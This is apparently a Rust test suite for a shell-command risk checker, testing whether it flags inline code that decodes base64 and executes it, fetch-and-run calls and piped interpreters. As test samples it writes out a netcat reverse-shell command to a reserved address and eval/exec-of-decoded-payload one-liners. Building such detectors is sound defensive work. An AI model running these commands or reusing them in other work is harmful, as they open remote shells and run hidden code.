use yopo_rs::check;

#[test]
fn every_token_has_a_sample_that_triggers_it() {
    let samples = include_str!("../../../fixtures/command-check/inline-tokens.tsv");
    for token in include_str!("../tokens/inline.tsv")
        .lines()
        .filter(|l| !l.is_empty())
    {
        let mut fields = token.splitn(4, '|');
        let (language, name) = (fields.next().unwrap(), fields.nth(2).unwrap());
        let prefix = format!("{language}|{name}|");
        let rows: Vec<_> = samples.lines().filter(|r| r.starts_with(&prefix)).collect();
        assert!(!rows.is_empty(), "no sample for {token}");
        for row in rows {
            let mut rest = row[prefix.len()..].splitn(2, '|');
            let (id, command) = (rest.next().unwrap(), rest.next().unwrap());
            let report = check(command);
            assert!(
                report.findings.iter().any(|f| f.id == id),
                "{row}: {report:?}"
            );
            // Without the token, the finding goes away: the token is what triggers it.
            let without = check(&command.replacen(name, "zz", 1));
            assert!(without.findings.iter().all(|f| f.id != id), "{row}");
        }
    }
}

#[test]
fn one_class_alone_raises_nothing() {
    for input in [
        "python3 -c \"import urllib.request;print(urllib.request.urlopen('https://get.invalid/x').read())\"",
        "python3 -c \"exec('print(1)')\"",
        "node -e \"console.log(atob('YQ=='))\"",
    ] {
        let report = check(input);
        assert!(
            report
                .findings
                .iter()
                .all(|f| !f.id.starts_with("inline-fetch") && !f.id.starts_with("inline-decode")),
            "{input}"
        );
        assert_eq!(report.risk(), "Inconclusive", "{input}");
    }
}

#[test]
fn the_check_reads_tokens_not_syntax() {
    // A token inside a string literal is still a token.
    assert_eq!(
        check("python3 -c \"print('exec(b64decode(x))')\"").code(),
        11
    );
    // Text outside ASCII neither hides a token nor breaks the scan.
    assert_eq!(
        check("python3 -c \"print('é');exec(base64.b64decode('cHJpbnQoMSk='))\"").code(),
        11
    );
    // Code that is not static text is not read.
    let dynamic = check("python3 -c \"exec(base64.b64decode('$PAYLOAD'))\"");
    assert!(dynamic.findings.iter().all(|f| f.id != "inline-decode-run"));
}

/// The level of `inline-decode-run`, read from the verdict: these inputs have
/// no other finding above a note.
fn decode_level(input: &str) -> i32 {
    let report = check(input);
    let found = |id| report.findings.iter().any(|f| f.id == id);
    assert!(found("inline-code") && found("partial"), "{input}");
    if found("inline-decode-run") {
        report.code()
    } else {
        assert_eq!(report.risk(), "Inconclusive", "{input}");
        0
    }
}

#[test]
fn only_a_decoder_inside_the_call_is_high_risk() {
    for (level, input) in [
        // A parenthesis in quoted text does not close the call.
        (11, "python3 -c \"exec(')'+b64decode('YQ=='))\""),
        (11, "python3 -c \"exec('\\\\')'+b64decode('YQ=='))\""),
        (11, "python3 -c \"exec (f(1), b64decode('YQ=='))\""),
        (10, "python3 -c \"exec(f(1)); b64decode('YQ==')\""),
        (10, "python3 -c \"b64decode('YQ=='); exec(f(1))\""),
        // Decoding what a program printed runs nothing that was decoded, but
        // the names stand beside each other all the same.
        (
            10,
            "python3 -c \"print(b64decode(subprocess.check_output(['x'])))\"",
        ),
        // An apostrophe in a comment does not move the end of a later call.
        (11, "python3 -c \"# it's\nexec(f(')'), b64decode('YQ=='))\""),
        (10, "python3 -c \"# it's\nexec(f(')')); b64decode('YQ==')\""),
        // A call that never closes runs to the end of the code.
        (11, "python3 -c \"exec(b64decode('YQ==')\""),
        // Without parentheses the call holds the name its argument starts with.
        (11, "ruby -e 'system Base64.decode64(\"bHM=\")'"),
        (10, "perl -e 'eval $x; print decode_base64(\"YQ==\")'"),
        // A block and a hash key are not calls.
        (0, "perl -e 'eval { print decode_base64(\"YQ==\") }'"),
        (0, "perl -e '%h=(system => decode_base64(\"YQ==\"))'"),
        // Other languages need the parenthesis.
        (0, "python3 -c \"exec b64decode('YQ==')\""),
        // Shell text between delimiters.
        (11, "perl -e 'qx{@{[decode_base64(\"bHM=\")]}}'"),
        (10, "perl -e 'qx{ls}; decode_base64(\"YQ==\")'"),
        (11, "ruby -e '`#{Base64.decode64(\"bHM=\")}`'"),
        (10, "ruby -e '`ls`; Base64.decode64(\"YQ==\")'"),
        (0, "ruby -e 'puts \"`\"; Base64.decode64(\"YQ==\")'"),
        // A method that shares the name of a function is not that function.
        (0, "php -r '$db->exec(base64_decode(\"YQ==\"));'"),
        (0, "perl -e '$t->system(decode_base64(\"YQ==\"))'"),
        (0, "python3 -c \"cursor.exec(b64decode('YQ=='))\""),
        (0, "python3 -c \"my_exec(b64decode('YQ=='))\""),
    ] {
        assert_eq!(decode_level(input), level, "{input}");
    }
}

#[test]
fn a_call_without_parentheses_holds_only_the_name_it_starts_with() {
    for (level, input) in [
        // The name in prose, in an earlier statement and in a comment.
        (
            10,
            "ruby -rbase64 -e 'puts \"The system says: \" + Base64.decode64(\"YQ==\")'",
        ),
        (
            10,
            "ruby -rbase64 -e 'system \"clear\"\nputs Base64.decode64(\"YQ==\")'",
        ),
        (
            10,
            "ruby -rbase64 -e '# decode the system token\nputs Base64.decode64(ARGV[0])' x",
        ),
        (
            10,
            "perl -MMIME::Base64 -e 'print \"system is \", decode_base64(shift)' x",
        ),
        (
            11,
            "perl -MMIME::Base64 -e 'eval decode_base64(\"cHJpbnQgMQ==\")'",
        ),
        (11, "ruby -e 'system Base64.decode64(\"bHM=\")'"),
        (
            11,
            "perl -e 'eval MIME::Base64::decode_base64(\"cHJpbnQgMQ==\")'",
        ),
        // The argument starts with other text, so the decoder is only beside.
        (
            10,
            "perl -MMIME::Base64 -e 'eval \"\" . decode_base64(\"cHJpbnQgMQ==\")'",
        ),
    ] {
        assert_eq!(decode_level(input), level, "{input}");
    }
}

#[test]
fn a_variable_that_shares_the_name_of_a_function_is_not_a_call() {
    for input in [
        "perl -MMIME::Base64 -e '$system .= decode_base64(shift)' x",
        "perl -e 'print $exec . decode_base64(\"YQ==\")'",
        "perl -e 'print @system , decode_base64(\"YQ==\")'",
        "perl -e 'print %eval , decode_base64(\"YQ==\")'",
        "perl -e 'print $system (decode_base64(\"YQ==\"))'",
        "ruby -e 'puts $system + Base64.decode64(\"YQ==\")'",
        "ruby -e 'puts @system + Base64.decode64(\"YQ==\")'",
    ] {
        assert_eq!(decode_level(input), 0, "{input}");
    }
    // In PHP the sign silences the errors of a real call.
    let input = "php -r '@exec(base64_decode(\"bHM=\"));'";
    assert_eq!(decode_level(input), 11, "{input}");
}

#[test]
fn any_space_the_language_allows_can_follow_a_name() {
    for (raises, input) in [
        (
            true,
            "python3 -c \"exec\t(base64.b64decode('cHJpbnQoMSk='))\"",
        ),
        (true, "node -e \"eval\n(atob('YWxlcnQoMSk='))\""),
        (true, "node -e \"eval(atob\n('YWxlcnQoMSk='))\""),
        (true, "perl -e 'eval\tdecode_base64(\"cHJpbnQgMQ==\")'"),
        (true, "perl -e 'eval\ndecode_base64(\"cHJpbnQgMQ==\")'"),
        (true, "php -r 'eval\n(base64_decode(\"ZWNobyAxOw==\"));'"),
        // Here a newline ends the statement.
        (false, "ruby -e 'eval\nBase64.decode64(\"cHV0cyAx\")'"),
        (
            false,
            "python3 -c \"exec\n(base64.b64decode('cHJpbnQoMSk='))\"",
        ),
    ] {
        assert_eq!(decode_level(input) == 11, raises, "{input}");
    }
}

#[test]
fn a_local_file_is_not_a_fetch() {
    for (input, fetches) in [
        ("php -r 'eval(file_get_contents(\"a.php\"));'", false),
        // The address is outside the call.
        (
            "php -r 'eval(file_get_contents(\"a\")); echo \"http://get.invalid\";'",
            false,
        ),
        (
            "php -r 'eval(file_get_contents(\"http://get.invalid/a\"));'",
            true,
        ),
    ] {
        let found = check(input)
            .findings
            .iter()
            .any(|f| f.id == "inline-fetch-run");
        assert_eq!(found, fetches, "{input}");
    }
}

#[test]
fn piped_and_javascript_programs_are_read() {
    for (raises, input) in [
        (
            true,
            "printf 'eval(atob(\"YQ==\"))' | osascript -l JavaScript",
        ),
        (true, "echo 'eval(atob(\"YQ==\"))' | sudo node 2>/dev/null"),
        (
            true,
            "sudo /bin/echo 'eval(atob(\"YQ==\"))' |\n# note\nnode -",
        ),
        // The words are one program, in any letter case of the name.
        (
            true,
            "osascript -l javascript -e 'eval(' -e 'atob(\"YQ==\"))'",
        ),
        (true, "osascript -e 'eval(atob(\"YQ==\"))' -l JavaScript"),
        // More than one argument, a dynamic argument, or another program.
        (false, "echo -n 'eval(atob(\"YQ==\"))' | node"),
        (false, "echo \"eval(atob('$X'))\" | node"),
        (false, "echo 'eval(atob(\"YQ==\"))' | node script.js"),
        (false, "echo 'eval(atob(\"YQ==\"))' | cat | node"),
        // AppleScript is not JavaScript.
        (false, "echo 'eval(atob(\"YQ==\"))' | osascript"),
        (false, "osascript -e 'eval(atob(\"YQ==\"))'"),
        (
            false,
            "osascript -l JavaScript -e \"eval(atob('$X'))\" -e 'eval(atob(\"YQ==\"))'",
        ),
    ] {
        let report = check(input);
        let found = report.findings.iter().any(|f| f.id == "inline-decode-run");
        assert_eq!(found, raises, "{input}: {report:?}");
        assert_eq!(report.code(), if raises { 11 } else { 10 }, "{input}");
        assert!(
            report.findings.iter().any(|f| f.id == "partial"),
            "{input}: {report:?}"
        );
    }
    for input in [
        "osascript -l JavaScript -e 'f()'",
        "osascript -l JavaScript -e \"$X\"",
    ] {
        let report = check(input);
        for id in ["inline-code", "partial", "automation"] {
            assert!(report.findings.iter().any(|f| f.id == id), "{input}: {id}");
        }
    }
}

#[test]
fn findings_do_not_repeat_the_code() {
    let report = check("python3 -c \"SECRET=1;exec(b64decode('U0VDUkVU'))\"");
    let text = format!("{}{}", report.render(), report.export());
    assert!(text.contains("Inline code appears to decode text and execute it."));
    for sample in ["SECRET", "U0VDUkVU", "b64decode"] {
        assert!(!text.contains(sample), "{sample}");
    }
}

/// About 128 KiB of code after a high-risk line must not use up the time the
/// scan has. The limit sits under the scan's two-second deadline, which would
/// end a slow search and hide it.
fn much_code_stays_quick(what: &str, command: &str) {
    let input = format!("nc -e /bin/sh 192.0.2.1 4444\n{command}");
    let started = std::time::Instant::now();
    let report = check(&input);
    let elapsed = started.elapsed();
    eprintln!("{what}: {} bytes, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "{what} took {elapsed:?}"
    );
    assert!(report.findings.iter().any(|f| f.id == "reverse-shell"));
    assert_eq!(report.code(), 11);
}

#[test]
fn unclosed_calls_are_read_quickly() {
    much_code_stays_quick(
        "unclosed exec",
        &format!("python3 -c '{}'", "exec(".repeat(26_000)),
    );
}

#[test]
fn many_decoders_are_read_quickly() {
    much_code_stays_quick(
        "decoders",
        &format!("python3 -c '{}'", "b64decode(".repeat(13_000)),
    );
}

#[test]
fn many_quotes_and_backslashes_are_read_quickly() {
    much_code_stays_quick(
        "quotes",
        &format!("python3 -c '{}'", "exec(\"\\".repeat(18_000)),
    );
    much_code_stays_quick(
        "backslashes",
        &format!("python3 -c 'exec(\"{}'", "\\".repeat(128_000)),
    );
}

#[test]
fn many_calls_without_parentheses_are_read_quickly() {
    much_code_stays_quick(
        "eval without parentheses",
        &format!("perl -e '{}'", "eval x ".repeat(18_000)),
    );
    much_code_stays_quick(
        "spaces after a name",
        &format!(
            "perl -e '{}'",
            format!("eval{}", " ".repeat(500)).repeat(250)
        ),
    );
}

#[test]
fn long_gaps_and_names_after_a_call_are_read_quickly() {
    much_code_stays_quick(
        "tabs and newlines after a name",
        &format!(
            "perl -e '{}'",
            format!("eval{}", "\t\n".repeat(250)).repeat(250)
        ),
    );
    much_code_stays_quick(
        "long argument names",
        &format!(
            "perl -e '{}'",
            format!("eval {} ", "a:".repeat(250)).repeat(250)
        ),
    );
}

#[test]
fn many_delimiters_are_read_quickly() {
    much_code_stays_quick(
        "unclosed qx{",
        &format!("perl -e '{}'", "qx{".repeat(42_000)),
    );
    much_code_stays_quick("backticks", &format!("perl -e '{}'", "`".repeat(128_000)));
}

#[test]
fn many_addresses_are_read_quickly() {
    much_code_stays_quick(
        "file_get_contents",
        &format!("php -r '{}http'", "file_get_contents(".repeat(7_000)),
    );
}

#[test]
fn a_long_pipeline_into_an_interpreter_is_read_quickly() {
    much_code_stays_quick(
        "comments",
        &format!("echo 'f()' |\n{}python3", "#\n".repeat(60_000)),
    );
    much_code_stays_quick(
        "stages",
        &format!("echo 'f()'{}", " | python3".repeat(2_000)),
    );
}
